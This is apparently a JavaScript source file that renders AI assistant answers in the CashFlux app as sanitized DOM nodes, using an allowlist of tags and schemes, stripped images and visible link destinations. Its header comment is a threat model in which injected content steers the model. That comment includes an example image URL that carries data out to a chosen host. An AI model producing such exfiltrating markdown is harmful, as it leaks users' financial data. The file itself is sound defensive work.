// CashFlux Markdown shim — turns an assistant answer into safe DOM nodes using the
// vendored marked + DOMPurify.
//
// The text is NOT trusted. A model writes it, and a bank description, an imported
// file or a fetched page can steer what the model writes; pinned answers can also
// arrive from another member of a shared workspace. So two things must hold:
//
//   1. No active markup. Only the tags and attributes a Markdown answer needs are
//      allowed, by name. Anything new in HTML stays out until it is added here.
//   2. Nothing loads by itself. An image, a stylesheet or a frame is a request, and
//      a request to a chosen address carries data out (![](https://host/?d=...)).
//      No allowed tag or attribute can start one. A link still can, but only when
//      somebody clicks it, so a link that leaves the app shows where it goes.
//
// It fails closed: when either library is missing or unsupported this returns false
// and the caller shows the answer as plain text.
(function () {
  var ALLOWED_TAGS = [
    "p", "br", "hr", "h1", "h2", "h3", "h4", "h5", "h6",
    "strong", "em", "b", "i", "del", "s", "sub", "sup",
    "code", "pre", "blockquote", "ul", "ol", "li", "a",
    "table", "thead", "tbody", "tr", "th", "td",
  ];
  var ALLOWED_ATTR = ["href", "align", "start"];
  // DOMPurify's own pattern with every scheme but these removed. Relative links are
  // kept: the assistant's tools hand back links such as /todo#id.
  var ALLOWED_URI = /^(?:https?:|mailto:|[^a-z]|[a-z+.-]+(?:[^a-z+.\-:]|$))/i;

  var parser = null;

  function escapeHTML(s) {
    return String(s == null ? "" : s)
      .replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  }

  function markdownParser() {
    if (!parser) {
      parser = new window.marked.Marked({
        renderer: {
          // An image becomes its description and a task box a character: the
          // elements themselves are removed below.
          image: function (href, title, text) { return escapeHTML(text); },
          checkbox: function (checked) { return checked ? "☑" : "☐"; },
        },
      });
    }
    return parser;
  }

  // describeLink keeps a link only when it goes somewhere acceptable, and makes the
  // destination of one that leaves the app visible in the text. A phone has no hover,
  // so the title alone would not do.
  function describeLink(a) {
    var raw = a.getAttribute("href");
    if (raw === null) return;
    var url = null;
    try { url = new URL(raw, document.baseURI); } catch (e) { /* removed below */ }
    if (url && url.protocol === location.protocol && url.host === location.host) return;
    var web = url && (url.protocol === "https:" || url.protocol === "http:");
    var mail = url && url.protocol === "mailto:";
    if ((!web && !mail) || url.username || url.password) {
      a.removeAttribute("href");
      return;
    }
    a.setAttribute("title", url.href);
    a.setAttribute("target", "_blank");
    a.setAttribute("rel", "noopener noreferrer");
    var destination = mail ? url.pathname : url.host;
    var label = a.textContent.trim();
    if (label !== raw && label !== url.href && label !== destination) {
      a.appendChild(document.createTextNode(" (" + destination + ")"));
    }
  }

  // cashfluxRenderMarkdown fills el with the rendered answer and returns true, or
  // leaves it alone and returns false when it cannot be done safely.
  window.cashfluxRenderMarkdown = function (el, text) {
    var purify = window.DOMPurify;
    // sanitize() hands its input back untouched in an unsupported browser.
    if (!el || !window.marked || !purify || purify.isSupported !== true) return false;
    try {
      // Nodes, not a string: assigning a string would parse the markup a second
      // time, and a difference between the two parses is how mutation XSS works.
      var nodes = purify.sanitize(markdownParser().parse(String(text)), {
        ALLOWED_TAGS: ALLOWED_TAGS,
        ALLOWED_ATTR: ALLOWED_ATTR,
        ALLOWED_URI_REGEXP: ALLOWED_URI,
        ALLOW_DATA_ATTR: false,
        ALLOW_ARIA_ATTR: false,
        RETURN_DOM_FRAGMENT: true,
      });
      Array.prototype.forEach.call(nodes.querySelectorAll("a"), describeLink);
      el.replaceChildren(nodes);
      return true;
    } catch (e) {
      console.warn("[markdown] answer shown as plain text:", e && e.message ? e.message : e);
      return false;
    }
  };
})();
